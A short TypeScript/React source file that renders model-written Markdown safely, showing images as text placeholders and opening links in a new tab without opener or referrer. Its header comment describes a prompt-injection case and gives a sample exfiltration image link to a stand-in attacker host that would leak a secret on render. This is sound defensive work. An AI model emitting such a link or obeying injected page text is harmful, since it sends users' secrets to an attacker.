// How devkit renders Markdown it did not write (model answers, reports holding them): nothing in it
// loads on its own. An image would be fetched as soon as the answer shows, so a prompt injection in
// the page could make the model write `![](https://attacker.test/?q=<secret>)` and leak data with no
// click: images are shown as a text placeholder instead. Links open only when clicked, in a new tab,
// without the opener or the referrer.
import type { Components } from "react-markdown";

/** The text shown in place of a Markdown image: `[image: alt]`. */
export const imagePlaceholder = (alt?: string | null): string => (alt?.trim() ? `[image: ${alt.trim()}]` : "[image]");

export const SAFE_MARKDOWN_COMPONENTS: Components = {
  a: ({ node: _n, ...props }) => <a {...props} target="_blank" rel="noopener noreferrer" />,
  img: ({ alt }) => <span className="md-image">{imagePlaceholder(alt)}</span>,
};
